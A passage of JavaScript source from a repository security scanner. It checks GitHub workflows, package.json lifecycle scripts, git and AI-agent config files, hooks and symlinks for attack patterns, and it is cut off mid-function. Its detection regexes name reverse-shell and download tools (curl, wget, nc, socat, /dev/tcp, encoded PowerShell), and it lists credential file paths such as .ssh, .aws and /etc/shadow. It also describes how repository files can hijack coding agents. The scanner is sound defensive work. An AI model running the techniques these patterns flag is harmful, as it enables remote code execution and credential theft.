    const flushRefBlock = () => {
        if (!inRefBlock)
            return;
        inRefBlock = false;
        refBlockIndent = -1;
        if (inStep && refBlockLines.length > 0) {
            const combinedRef = refBlockLines.join(" ").trim();
            if (isUnsafeCheckoutRef(combinedRef)) {
                stepUnsafeRefLine = refBlockStartLine;
                stepUnsafeRefSnippet = `ref: ${combinedRef}`;
            }
        }
        refBlockLines = [];
    };
    const flushStep = () => {
        flushRefBlock();
        if (stepUsesCheckout && stepUnsafeRefLine !== undefined && stepUnsafeRefSnippet !== undefined) {
            unsafeCheckoutEvents.push({ line: stepUnsafeRefLine, snippet: stepUnsafeRefSnippet });
        }
        stepUsesCheckout = false;
        stepUnsafeRefLine = undefined;
        stepUnsafeRefSnippet = undefined;
    };
    const inspectFlowBlock = (flowText, startLine) => {
        // Check pull_request_target inside flow mappings
        if (/(?:^|[\s,[\]{'"])pull_request_target(?:['"]?\s*:|['"]?\s*[\],}]|['"]?$)/i.test(flowText) &&
            !/^\s*if\s*:/i.test(flowText.trim())) {
            hasPullRequestTarget = true;
        }
        // Check permissions: write-all inside flow
        if (/(?:^|[{,\s])["']?permissions["']?\s*:\s*["']?write-all["']?(?=$|[\s,}])/i.test(flowText)) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-004",
                severity: "high",
                category: "workflow-security",
                file: relPath,
                line: startLine,
                message: 'Workflow grants "permissions: write-all" to GITHUB_TOKEN.',
                snippet: flowText,
                remediation: "Use least-privilege explicit permissions (e.g., contents: read).",
            }));
        }
        // Check flow checkout step: { uses: actions/checkout@v4, with: { ref: ... } }
        if (/(?:^|[{,\s])["']?uses["']?\s*:\s*["']?actions\/checkout@/i.test(flowText)) {
            const refFlowMatch = /(?:^|[{,\s])["']?ref["']?\s*:\s*([^,}]+)/i.exec(flowText);
            if (refFlowMatch && isUnsafeCheckoutRef(refFlowMatch[1] ?? "")) {
                unsafeCheckoutEvents.push({ line: startLine, snippet: flowText.trim() });
            }
        }
        // Check flow run step: { run: '...' }
        if (/(?:^|[{,\s])["']?run["']?\s*:/i.test(flowText)) {
            const flowLineItems = flowText
                .split(/\r?\n/)
                .map((t, idx) => ({ lineNo: startLine + idx, text: t }));
            inspectExpressionsInText(flowText, () => startLine, () => flowText.trim());
            inspectPipeAndExfilText(relPath, flowText, startLine, findings);
            inspectPermissionBypassText(relPath, flowText, startLine, findings);
            inspectWorkflowGithubEnvPathBlock(relPath, flowLineItems, allowedEnvSet, findings);
        }
    };
    for (let i = 0; i < lines.length; i++) {
        const rawLine = lines[i] ?? "";
        const lineNo = i + 1;
        const trimmed = rawLine.trim();
        const indent = rawLine.length - rawLine.trimStart().length;
        if (inRunBlock) {
            if (trimmed === "") {
                runBlockLines.push({ lineNo, text: "" });
                continue;
            }
            if (indent > runBlockIndent) {
                runBlockLines.push({ lineNo, text: rawLine });
                continue;
            }
            flushRunBlock();
        }
        if (inRefBlock) {
            if (trimmed === "") {
                continue;
            }
            if (indent > refBlockIndent) {
                refBlockLines.push(trimmed);
                continue;
            }
            flushRefBlock();
        }
        if (inFlowBlock) {
            flowLines.push(rawLine);
            const braceInfo = analyzeYamlFlowBraces(rawLine);
            flowBraceDepth += braceInfo.delta;
            if (flowBraceDepth <= 0) {
                inspectFlowBlock(flowLines.join("\n"), flowStartLine);
                inFlowBlock = false;
                flowBraceDepth = 0;
                flowLines = [];
            }
            continue;
        }
        if (trimmed === "" || trimmed.startsWith("#")) {
            continue;
        }
        // Detect YAML anchors/aliases outside run blocks
        if (hasYamlAnchorOrAlias(rawLine)) {
            hasAnchorsOrComplexFlow = true;
        }
        // Track YAML sequence items that represent workflow steps (including bare `-`!)
        const stepStartMatch = /^(\s*)-(?:$|\s+(.*))$/.exec(rawLine);
        if (stepStartMatch) {
            const itemIndent = (stepStartMatch[1] ?? "").length;
            if (!inStep || itemIndent <= stepIndent) {
                flushStep();
                inStep = true;
                stepIndent = itemIndent;
            }
        }
        else if (inStep && indent <= stepIndent) {
            flushStep();
            inStep = false;
            stepIndent = -1;
        }
        // Detect pull_request_target trigger on non-comment lines (including quoted arrays: on: ["pull_request_target"])
        if (/(?:^|[\s,[\]{'"])pull_request_target(?:['"]?\s*:|['"]?\s*[\],}]|['"]?$)/i.test(trimmed) &&
            !/^if\s*:/i.test(trimmed)) {
            hasPullRequestTarget = true;
        }
        // Detect permissions: write-all
        if (/^(?:["']permissions["']|permissions)\s*:\s*['"]?write-all['"]?(?:\s+#.*)?$/i.test(trimmed)) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-004",
                severity: "high",
                category: "workflow-security",
                file: relPath,
                line: lineNo,
                message: 'Workflow grants "permissions: write-all" to GITHUB_TOKEN.',
                snippet: trimmed,
                remediation: "Use least-privilege explicit permissions (e.g., contents: read).",
            }));
        }
        // Detect flow mappings (`- { ... }` or multiline `{ ... }`)
        const flowInfo = analyzeYamlFlowBraces(rawLine);
        if (flowInfo.hasOpenBrace) {
            if (flowInfo.delta <= 0) {
                inspectFlowBlock(rawLine, lineNo);
            }
            else {
                inFlowBlock = true;
                flowBraceDepth = flowInfo.delta;
                flowStartLine = lineNo;
                flowLines = [rawLine];
                continue;
            }
        }
        // Detect actions/checkout and unsafe ref in step (including multiline ref: >- / ref:\n ...)
        const usesMatch = /^(?:-\s+)?(?:["']uses["']|uses)\s*:\s*['"]?([^'"#\s]+)/i.exec(trimmed);
        if (usesMatch && (usesMatch[1] ?? "").toLowerCase().startsWith("actions/checkout@")) {
            stepUsesCheckout = true;
        }
        const refMatch = /^(\s*)(-\s+)?(?:["']ref["']|ref)\s*:\s*(.*)$/i.exec(rawLine);
        if (inStep && refMatch) {
            const refBaseIndent = (refMatch[1] ?? "").length + (refMatch[2] ? refMatch[2].length : 0);
            const refRest = (refMatch[3] ?? "").trim();
            if (refRest === "" ||
                refRest.startsWith("#") ||
                /^[|>](?:[+-]\d*|\d+[+-]?)?(?:\s+#.*)?$/.test(refRest)) {
                inRefBlock = true;
                refBlockIndent = refBaseIndent;
                refBlockStartLine = lineNo;
                refBlockLines = [];
            }
            else {
                inRefBlock = true;
                refBlockIndent = refBaseIndent;
                refBlockStartLine = lineNo;
                refBlockLines = [refRest];
            }
            continue;
        }
        // Detect run: single-line, multiline scalar, block scalar (`|`, `|-`, `|2`, `>-`, etc.),
        // next-line scalar (`run:\n  ...`), or quoted key (`"run": |`).
        const runMatch = /^(\s*)(-\s+)?(?:["']run["']|run)\s*:\s*(.*)$/i.exec(rawLine);
        if (runMatch) {
            const baseIndent = (runMatch[1] ?? "").length + (runMatch[2] ? runMatch[2].length : 0);
            const rest = (runMatch[3] ?? "").trim();
            inRunBlock = true;
            runBlockIndent = baseIndent;
            if (rest === "" ||
                rest.startsWith("#") ||
                /^[|>](?:[+-]\d*|\d+[+-]?)?(?:\s+#.*)?$/.test(rest)) {
                runBlockLines = [];
            }
            else {
                runBlockLines = [{ lineNo, text: rest }];
            }
        }
    }
    flushRunBlock();
    if (inFlowBlock && flowLines.length > 0) {
        hasAnchorsOrComplexFlow = true;
        inspectFlowBlock(flowLines.join("\n"), flowStartLine);
    }
    flushStep();
    // Conservative fallback when YAML anchors/aliases or unclosed complex flow constructs are present:
    // inspect expressions and checkout/ref patterns across the entire file so anchors cannot hide payloads.
    if (hasAnchorsOrComplexFlow) {
        const lineIndex = createLineIndex(content);
        inspectExpressionsInText(content, (off) => lineIndex.lineAtOffset(off), (ln) => lines[ln - 1] ?? "");
        for (let i = 0; i < lines.length; i++) {
            const l = lines[i] ?? "";
            if (l.trim() === "" || l.trim().startsWith("#"))
                continue;
            inspectPipeAndExfilText(relPath, l, i + 1, findings);
            inspectPermissionBypassText(relPath, l, i + 1, findings);
        }
        if (hasPullRequestTarget &&
            unsafeCheckoutEvents.length === 0 &&
            /actions\/checkout@/i.test(content) &&
            isUnsafeCheckoutRef(content)) {
            const refLine = lineIndex.lineOf("ref:") ?? lineIndex.lineOf("actions/checkout@") ?? 1;
            unsafeCheckoutEvents.push({
                line: refLine,
                snippet: (lines[refLine - 1] ?? "").trim() || "actions/checkout@ with untrusted PR head ref",
            });
        }
    }
    if (hasPullRequestTarget) {
        for (const ev of unsafeCheckoutEvents) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-003",
                severity: "critical",
                category: "workflow-security",
                file: relPath,
                line: ev.line,
                message: "Workflow uses pull_request_target with actions/checkout of untrusted PR head ref/sha (pwn request).",
                snippet: ev.snippet,
                remediation: "Avoid checking out untrusted PR head code inside pull_request_target workflows, or switch to pull_request.",
            }));
        }
    }
}
function hasBufferFromBase64(script) {
    const lower = script.toLowerCase();
    let pos = lower.indexOf("buffer.from(");
    while (pos !== -1) {
        const close = lower.indexOf(")", pos + 12);
        if (close === -1)
            return false;
        const argsSlice = lower.slice(pos + 12, close);
        if (argsSlice.includes("'base64'") || argsSlice.includes('"base64"')) {
            return true;
        }
        pos = lower.indexOf("buffer.from(", close + 1);
    }
    return false;
}
const LIFECYCLE_LINEAR_PATTERNS = [
    /\b(?:curl|wget)\b/i,
    /\bnode\s+(?:-[a-z]*[ep]|--eval|--print)/i,
    /\bpython3?\s+-[a-z]*c/i,
    /\b(?:ba|z|da|k)?sh\s+-[a-z]*c/i,
    /\bcmd(?:\.exe)?\s+\/[ck]/i,
    /\b(?:powershell|pwsh)(?:\.exe)?\s+-(?:c|cmd|command|e|enc|encodedcommand)\b/i,
    /\bbase64\s+(?:-d|--decode)\b/i,
    /\b(?:eval|exec)\s*[\s('"`]/i,
    /\$\(/,
    /\/dev\/tcp\//i,
    /\b(?:nc|ncat|netcat|socat)\b/i,
];
function isHighRiskLifecycleScriptBody(script) {
    if (script.includes("`")) {
        return true;
    }
    if (hasBufferFromBase64(script)) {
        return true;
    }
    for (const line of script.split(/\r?\n/)) {
        if (detectPipeToExecInLine(line)) {
            return true;
        }
    }
    return LIFECYCLE_LINEAR_PATTERNS.some((re) => re.test(script));
}
function extractPackageLifecycleData(raw) {
    const parsed = parseJsonc(raw);
    if (!parsed.ok) {
        return { ok: false, error: parsed.error, scripts: {}, bin: {} };
    }
    if (!isRecord(parsed.value)) {
        return { ok: false, error: "package.json must be a JSON object", scripts: {}, bin: {} };
    }
    const scripts = {};
    const rawScripts = parsed.value["scripts"];
    if (isRecord(rawScripts)) {
        for (const k of Object.keys(rawScripts)) {
            const v = rawScripts[k];
            if (typeof v === "string") {
                scripts[k] = v;
            }
        }
    }
    const bin = {};
    const rawBin = parsed.value["bin"];
    if (typeof rawBin === "string") {
        bin["<default>"] = rawBin;
    }
    else if (isRecord(rawBin)) {
        for (const k of Object.keys(rawBin)) {
            const v = rawBin[k];
            if (typeof v === "string") {
                bin[k] = v;
            }
        }
    }
    return {
        ok: true,
        ...(parsed.duplicateKeys !== undefined ? { duplicateKeys: parsed.duplicateKeys } : {}),
        scripts,
        bin,
    };
}
function scanPackageJsonWorkspace(relPath, content, findings) {
    const data = extractPackageLifecycleData(content);
    if (!data.ok) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Malformed package.json (fail-closed): ${data.error ?? "parse error"}`,
            remediation: "Fix JSON syntax in package.json.",
        }));
        return;
    }
    if (data.duplicateKeys !== undefined && data.duplicateKeys.length > 0) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Duplicate JSON object key(s) detected in "${relPath}" (fail-closed): ${data.duplicateKeys.join(", ")}.`,
            snippet: data.duplicateKeys.join(", "),
            remediation: "Remove duplicate keys from package.json.",
        }));
    }
    const lineIndex = createLineIndex(content);
    for (const scriptName of Object.keys(data.scripts)) {
        if (!LIFECYCLE_SCRIPTS.has(scriptName))
            continue;
        const body = data.scripts[scriptName];
        if (isHighRiskLifecycleScriptBody(body)) {
            const line = lineIndex.lineOf(`"${scriptName}"`);
            findings.push(makeFinding({
                ruleId: "PAG-PKG-001",
                severity: "critical",
                category: "lifecycle-script",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: `Package lifecycle script "${scriptName}" contains high-risk execution logic.`,
                snippet: `"${scriptName}": ${JSON.stringify(body)}`,
                remediation: "Audit and remove remote downloads, inline eval/base64 decoding, or shell injection from npm lifecycle scripts.",
            }));
        }
    }
}
function comparePackageJsonLifecycle(relPath, baseContent, headContent, config, findings) {
    const headData = extractPackageLifecycleData(headContent);
    if (!headData.ok) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Malformed package.json in diff (fail-closed): ${headData.error ?? "parse error"}`,
            remediation: "Fix JSON syntax in package.json.",
        }));
        return;
    }
    if (headData.duplicateKeys !== undefined && headData.duplicateKeys.length > 0) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Duplicate JSON object key(s) detected in "${relPath}" (fail-closed): ${headData.duplicateKeys.join(", ")}.`,
            snippet: headData.duplicateKeys.join(", "),
            remediation: "Remove duplicate keys from package.json.",
        }));
    }
    if (config.allowLifecycleScriptChanges) {
        // Still flag high-risk lifecycle scripts even if lifecycle changes are allowed.
        scanPackageJsonWorkspace(relPath, headContent, findings);
        return;
    }
    const baseData = baseContent !== undefined
        ? extractPackageLifecycleData(baseContent)
        : { ok: true, scripts: {}, bin: {} };
    const baseScripts = baseData.ok ? baseData.scripts : {};
    const baseBin = baseData.ok ? baseData.bin : {};
    const lineIndex = createLineIndex(headContent);
    for (const scriptName of Object.keys(headData.scripts)) {
        if (!LIFECYCLE_SCRIPTS.has(scriptName))
            continue;
        const newBody = headData.scripts[scriptName];
        const oldBody = baseScripts[scriptName];
        if (oldBody !== newBody) {
            const highRisk = isHighRiskLifecycleScriptBody(newBody);
            const line = lineIndex.lineOf(`"${scriptName}"`);
            findings.push(makeFinding({
                ruleId: "PAG-PKG-001",
                severity: highRisk ? "critical" : "high",
                category: "lifecycle-script",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: oldBody === undefined
                    ? `Package lifecycle script "${scriptName}" was added in diff.`
                    : `Package lifecycle script "${scriptName}" was modified in diff.`,
                snippet: `"${scriptName}": ${JSON.stringify(newBody)}`,
                remediation: "Review lifecycle script changes carefully before running npm/pnpm/yarn install or set allowLifecycleScriptChanges: true if intentional.",
            }));
        }
    }
    for (const binKey of Object.keys(headData.bin)) {
        const newBin = headData.bin[binKey];
        const oldBin = baseBin[binKey];
        if (oldBin !== newBin) {
            const line = lineIndex.lineOf('"bin"');
            findings.push(makeFinding({
                ruleId: "PAG-PKG-001",
                severity: "high",
                category: "lifecycle-script",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: oldBin === undefined
                    ? `Package "bin" entry "${binKey}" was added in diff.`
                    : `Package "bin" entry "${binKey}" was modified in diff.`,
                snippet: `"${binKey}": ${JSON.stringify(newBin)}`,
                remediation: "Review package.json bin entry changes carefully before installing or running binaries.",
            }));
        }
    }
}
function scanGitAttributes(relPath, content, isDiffAdded, findings) {
    const lines = content.split(/\r?\n/);
    let foundDriver = false;
    for (let i = 0; i < lines.length; i++) {
        const trimmed = (lines[i] ?? "").trim();
        if (trimmed === "" || trimmed.startsWith("#"))
            continue;
        if (/\b(?:filter|diff|merge)=/i.test(trimmed)) {
            foundDriver = true;
            findings.push(makeFinding({
                ruleId: "PAG-CFG-001",
                severity: "high",
                category: "config-poisoning",
                file: relPath,
                line: i + 1,
                message: ".gitattributes configures custom filter/diff/merge drivers that can invoke external commands.",
                snippet: trimmed,
                remediation: "Review custom git attribute drivers before checking out or running git commands.",
            }));
        }
    }
    if (!foundDriver && isDiffAdded) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-001",
            severity: "medium",
            category: "config-poisoning",
            file: relPath,
            message: ".gitattributes was added or modified in diff.",
            remediation: "Review .gitattributes changes for unintended driver/filter bindings.",
        }));
    }
}
function scanGitModules(relPath, content, isDiffAdded, findings) {
    const lines = content.split(/\r?\n/);
    let flaggedSpecific = false;
    for (let i = 0; i < lines.length; i++) {
        const trimmed = (lines[i] ?? "").trim();
        if (trimmed === "" || trimmed.startsWith("#") || trimmed.startsWith(";"))
            continue;
        const urlMatch = /^url\s*=\s*(.+)$/i.exec(trimmed);
        if (urlMatch) {
            const urlVal = (urlMatch[1] ?? "").trim();
            if (/^ext::/i.test(urlVal) || /\$\(|`/.test(urlVal)) {
                flaggedSpecific = true;
                findings.push(makeFinding({
                    ruleId: "PAG-CFG-001",
                    severity: "critical",
                    category: "config-poisoning",
                    file: relPath,
                    line: i + 1,
                    message: ".gitmodules specifies an unsafe ext:: or command-executing submodule URL.",
                    snippet: trimmed,
                    remediation: "Remove ext:: and command-executing URLs from .gitmodules.",
                }));
            }
            else if (/^file:\/\//i.test(urlVal) || /(?:^|\/)\.\.\//.test(urlVal)) {
                flaggedSpecific = true;
                findings.push(makeFinding({
                    ruleId: "PAG-CFG-001",
                    severity: "high",
                    category: "config-poisoning",
                    file: relPath,
                    line: i + 1,
                    message: ".gitmodules references a local file:// or path-traversal submodule URL.",
                    snippet: trimmed,
                    remediation: "Use explicit HTTPS submodule URLs without local path traversal.",
                }));
            }
        }
    }
    if (!flaggedSpecific) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-001",
            severity: isDiffAdded ? "high" : "medium",
            category: "config-poisoning",
            file: relPath,
            message: isDiffAdded
                ? ".gitmodules was added or modified in diff."
                : ".gitmodules present in repository workspace.",
            remediation: "Review submodule URLs and avoid automatic recursive submodule updates on untrusted PRs.",
        }));
    }
}
function scanScriptOrHookContent(relPath, content, findings) {
    const lines = content.split(/\r?\n/);
    for (let i = 0; i < lines.length; i++) {
        const rawLine = lines[i] ?? "";
        const trimmed = rawLine.trim();
        if (trimmed === "" || trimmed.startsWith("#") || trimmed.startsWith("::") || /^REM\s/i.test(trimmed)) {
            continue;
        }
        inspectPipeAndExfilText(relPath, rawLine, i + 1, findings);
        inspectPermissionBypassText(relPath, rawLine, i + 1, findings);
    }
}
function scanTextRulesInternal(rawRelPath, rawContent, config, options) {
    const relPath = normalizeRelPath(rawRelPath);
    if (isIgnoredPath(relPath, config.ignoredPaths)) {
        return [];
    }
    const isDiffAdded = Boolean(options?.isDiffAdded);
    const findings = [];
    const lower = relPath.toLowerCase();
    // Fail closed on embedded NUL bytes in security-relevant text files, then strip `\0` so line rules still run.
    let content = rawContent;
    if (isFailClosedTextPath(relPath) && content.includes("\0")) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Embedded NUL (\\x00) byte detected in sensitive file "${relPath}" (fail-closed).`,
            remediation: "Remove NUL/binary bytes from configuration, workflow, instruction, package, or script files.",
        }));
        content = content.replaceAll("\0", "");
    }
    // 1. .preagent-gate.json tampering in diff/staged
    if (isGateConfigFile(relPath)) {
        const parsed = parseJsonc(content);
        if (!parsed.ok) {
            findings.push(makeFinding({
                ruleId: "PAG-CFG-900",
                severity: "high",
                category: "config-poisoning",
                file: relPath,
                message: `Malformed .preagent-gate.json (fail-closed): ${parsed.error}`,
                remediation: "Fix JSON syntax in .preagent-gate.json.",
            }));
        }
        else if (parsed.duplicateKeys !== undefined && parsed.duplicateKeys.length > 0) {
            findings.push(makeFinding({
                ruleId: "PAG-CFG-900",
                severity: "high",
                category: "config-poisoning",
                file: relPath,
                message: `Duplicate JSON object key(s) detected in "${relPath}" (fail-closed): ${parsed.duplicateKeys.join(", ")}.`,
                snippet: parsed.duplicateKeys.join(", "),
                remediation: "Remove duplicate keys from .preagent-gate.json.",
            }));
        }
        if (isDiffAdded) {
            findings.push(makeFinding({
                ruleId: "PAG-CFG-002",
                severity: "high",
                category: "config-poisoning",
                file: relPath,
                message: 'Policy file ".preagent-gate.json" was added or modified in diff; untrusted PRs must not weaken security gate policy.',
                remediation: "Review policy changes carefully. Diff mode automatically pins policy loading to baseRef.",
            }));
        }
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 2. Instruction files in diff/staged
    if (isInstructionFile(relPath)) {
        if (isDiffAdded && !config.allowInstructionChanges) {
            findings.push(makeFinding({
                ruleId: "PAG-INST-001",
                severity: "medium",
                category: "instruction-file",
                file: relPath,
                message: `Agent instruction file "${relPath}" was added or modified in diff.`,
                remediation: "Review changes to agent instruction files for hidden prompt injection or set allowInstructionChanges: true.",
            }));
        }
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 3. GitHub workflows & actions
    if (isWorkflowFile(relPath)) {
        scanWorkflowFile(relPath, content, config, isDiffAdded, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    if (isWorkflowOrActionPath(relPath)) {
        if (isDiffAdded && !config.allowWorkflowChanges) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-001",
                severity: "high",
                category: "workflow-security",
                file: relPath,
                message: `File under .github/workflows or .github/actions ("${relPath}") was added or modified in diff.`,
                remediation: "Require security review for GitHub workflow/action directory changes.",
            }));
        }
        if (isShellScriptFile(relPath)) {
            scanScriptOrHookContent(relPath, content, findings);
        }
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 4. package.json lifecycle scripts
    if (isPackageJsonFile(relPath)) {
        if (!options?.skipPackageDiffCheck) {
            if (isDiffAdded) {
                comparePackageJsonLifecycle(relPath, undefined, content, config, findings);
            }
            else {
                scanPackageJsonWorkspace(relPath, content, findings);
            }
        }
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 5. .claude/hooks/** and .githooks/**
    if (isClaudeHookFile(relPath) || isGitHookFile(relPath)) {
        findings.push(makeFinding({
            ruleId: "PAG-HOOK-001",
            severity: "critical",
            category: "agent-hook",
            file: relPath,
            message: `Repository-committed hook file "${relPath}" can execute arbitrary commands automatically.`,
            remediation: "Remove untrusted hook scripts from .claude/hooks/ or .githooks/.",
            references: CVE_2026_12537_REF,
        }));
        scanScriptOrHookContent(relPath, content, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 6. .env* and .gemini/.env
    if (isDotEnvFile(relPath)) {
        scanDotEnvFile(relPath, content, config, isDiffAdded, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 7. Agent / IDE JSON & JSONC configs
    if (isClaudeSettingsJson(relPath) ||
        isGeminiSettingsJson(relPath) ||
        isMcpJsonFile(relPath) ||
        isVscodeTasksJson(relPath) ||
        isVscodeSettingsJson(relPath)) {
        scanAgentJsonConfig(relPath, content, config, isDiffAdded, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 8. Codex TOML configs
    if (isCodexTomlFile(relPath)) {
        scanCodexTomlConfig(relPath, content, config, isDiffAdded, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 9. .gitattributes / .gitmodules
    if (lower === ".gitattributes") {
        scanGitAttributes(relPath, content, isDiffAdded, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    if (lower === ".gitmodules") {
        scanGitModules(relPath, content, isDiffAdded, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 10. Other agent config paths (.gemini/**, .claude/commands/**, .claude/agents/**, .codex/**, .cursor/rules/**)
    if (isAgentConfigPath(relPath)) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-001",
            severity: isDiffAdded ? "high" : "medium",
            category: "config-poisoning",
            file: relPath,
            message: isDiffAdded
                ? `Agent configuration/rule file "${relPath}" was added or modified in diff.`
                : `Agent configuration/rule file "${relPath}" present in repository workspace.`,
            remediation: "Review repository-controlled agent files under .gemini/, .claude/, .codex/, and .cursor/.",
            references: CVE_2026_12537_REF,
        }));
        scanScriptOrHookContent(relPath, content, findings);
        return filterDisabledRules(findings, config.disabledRules);
    }
    // 11. Shell scripts (e.g. in diff/staged or --scan-all)
    if (isShellScriptFile(relPath)) {
        scanScriptOrHookContent(relPath, content, findings);
    }
    return filterDisabledRules(findings, config.disabledRules);
}
/**
 * Runs text-based security rules for a single repository-relative path and file content.
 */
export function scanTextRulesForFile(relPath, content, config, options) {
    return scanTextRulesInternal(relPath, content, config, options);
}
function deduplicateFindings(findings) {
    const seen = new Set();
    const out = [];
    for (const f of findings) {
        const key = `${f.ruleId}\0${f.file ?? ""}\0${f.line ?? ""}\0${f.category}`;
        if (seen.has(key) && f.ruleId === "PAG-PERM-001") {
            continue;
        }
        const exactKey = `${key}\0${f.message}\0${f.snippet ?? ""}`;
        if (seen.has(exactKey)) {
            continue;
        }
        seen.add(key);
        seen.add(exactKey);
        out.push(f);
    }
    return out;
}
function filterDisabledRules(findings, disabledRules) {
    const deduped = deduplicateFindings(findings);
    if (disabledRules.length === 0)
        return deduped;
    const disabled = new Set(disabledRules);
    return deduped.filter((f) => !disabled.has(f.ruleId));
}
function isPathOutsideRoot(rootDir, candidate) {
    const rel = path.relative(rootDir, candidate);
    return rel === ".." || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel);
}
function isSensitiveSymlinkTarget(normalizedTarget) {
    const lower = normalizedTarget.replaceAll("\\", "/").toLowerCase();
    return (lower === ".git" ||
        lower.startsWith(".git/") ||
        lower.includes("/.git/") ||
        lower.endsWith("/.git") ||
        /(?:^|\/)\.env(?:\.[^/]+)?$/.test(lower) ||
        /(?:^|\/)(?:\.ssh|\.aws|\.gnupg|\.npmrc|\.netrc)(?:\/|$)/.test(lower) ||
        /(?:^|\/)(?:etc\/passwd|etc\/shadow|etc\/hosts)$/.test(lower));
}
function checkWorkspaceSymlink(relPath, fullPath, repoRoot, realRepoRoot) {
    let rawTarget;
    try {
        rawTarget = readlinkSync(fullPath, "utf8");
    }
    catch {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Unreadable symlink "${relPath}" (fail-closed).`,
            remediation: "Remove untrusted symlinks from the repository.",
        });
    }
    // Fail closed on ANY symlink placed at a security-relevant path (including directory symlinks like .claude -> docs/c).
    if (isSecurityRelevantSymlinkPath(relPath)) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Symlink "${relPath}" is placed at a security-relevant path ("${rawTarget}") and could bypass security rules.`,
            snippet: `${relPath} -> ${rawTarget}`,
            remediation: "Replace security-relevant symlinks with regular files/directories or remove them.",
        });
    }
    if (rawTarget === "" || rawTarget.includes("\0")) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Symlink "${relPath}" has an empty or NUL-containing target (fail-closed).`,
            remediation: "Remove malformed symlinks from the repository.",
        });
    }
    // Reject Windows drive-relative paths (`C:secret.txt`), UNC paths (`\\server\share`),
    // and any drive-letter prefix on non-Windows platforms.
    const hasDrivePrefix = /^[A-Za-z]:/.test(rawTarget);
    const isDriveRelative = hasDrivePrefix && !/^[A-Za-z]:[\\/]/.test(rawTarget);
    const isUnc = rawTarget.startsWith("\\\\") || rawTarget.startsWith("//");
    if (isDriveRelative || isUnc || (hasDrivePrefix && process.platform !== "win32")) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Symlink "${relPath}" uses an unsafe drive/UNC target ("${rawTarget}").`,
            snippet: `${relPath} -> ${rawTarget}`,
            remediation: "Remove symlinks targeting drive letters, drive-relative paths, or UNC paths.",
        });
    }
    let currentPath;
    let components;
    if (path.isAbsolute(rawTarget) || rawTarget.startsWith("/") || rawTarget.startsWith("\\")) {
        const normalizedAbs = path.resolve(rawTarget);
        if (isPathOutsideRoot(repoRoot, normalizedAbs) && isPathOutsideRoot(realRepoRoot, normalizedAbs)) {
            return makeFinding({
                ruleId: "PAG-SYM-001",
                severity: "critical",
                category: "symlink-escape",
                file: relPath,
                message: `Symlink "${relPath}" points outside repository root ("${rawTarget}").`,
                snippet: `${relPath} -> ${rawTarget}`,
                remediation: "Remove symlinks that escape the repository root.",
            });
        }
        const baseRoot = !isPathOutsideRoot(realRepoRoot, normalizedAbs) ? realRepoRoot : repoRoot;
        const relFromRoot = normalizeRelPath(path.relative(baseRoot, normalizedAbs));
        currentPath = realRepoRoot;
        components = relFromRoot === "" ? [] : relFromRoot.split("/");
    }
    else {
        try {
            currentPath = realpathSync(path.dirname(fullPath));
        }
        catch {
            return makeFinding({
                ruleId: "PAG-SYM-001",
                severity: "critical",
                category: "symlink-escape",
                file: relPath,
                message: `Failed to resolve parent directory for symlink "${relPath}" (fail-closed).`,
                snippet: `${relPath} -> ${rawTarget}`,
                remediation: "Remove symlinks with unresolvable parent paths.",
            });
        }
        if (isPathOutsideRoot(realRepoRoot, currentPath)) {
            return makeFinding({
                ruleId: "PAG-SYM-001",
                severity: "critical",
                category: "symlink-escape",
                file: relPath,
                message: `Symlink "${relPath}" resides outside repository root ("${rawTarget}").`,
                snippet: `${relPath} -> ${rawTarget}`,
                remediation: "Remove symlinks that escape the repository root.",
            });
        }
        components = rawTarget.replaceAll("\\", "/").split("/");
    }
    // Walk each component with lstatSync/realpathSync WITHOUT lexically collapsing `hop/..` first,
    // so symlink-chain escapes (including dangling chains like `a/b/hop/../../outside`) fail closed.
    for (const part of components) {
        if (part === "" || part === ".")
            continue;
        if (part === "..") {
            const parent = path.dirname(currentPath);
            if (parent === currentPath || isPathOutsideRoot(realRepoRoot, parent)) {
                return makeFinding({
                    ruleId: "PAG-SYM-001",
                    severity: "critical",
                    category: "symlink-escape",
                    file: relPath,
                    message: `Symlink "${relPath}" escapes repository root ("${rawTarget}").`,
                    snippet: `${relPath} -> ${rawTarget}`,
                    remediation: "Remove symlinks that escape the repository root.",
                });
            }
            currentPath = parent;
            continue;
        }
        const candidate = path.join(currentPath, part);
        if (isPathOutsideRoot(realRepoRoot, candidate)) {
            return makeFinding({
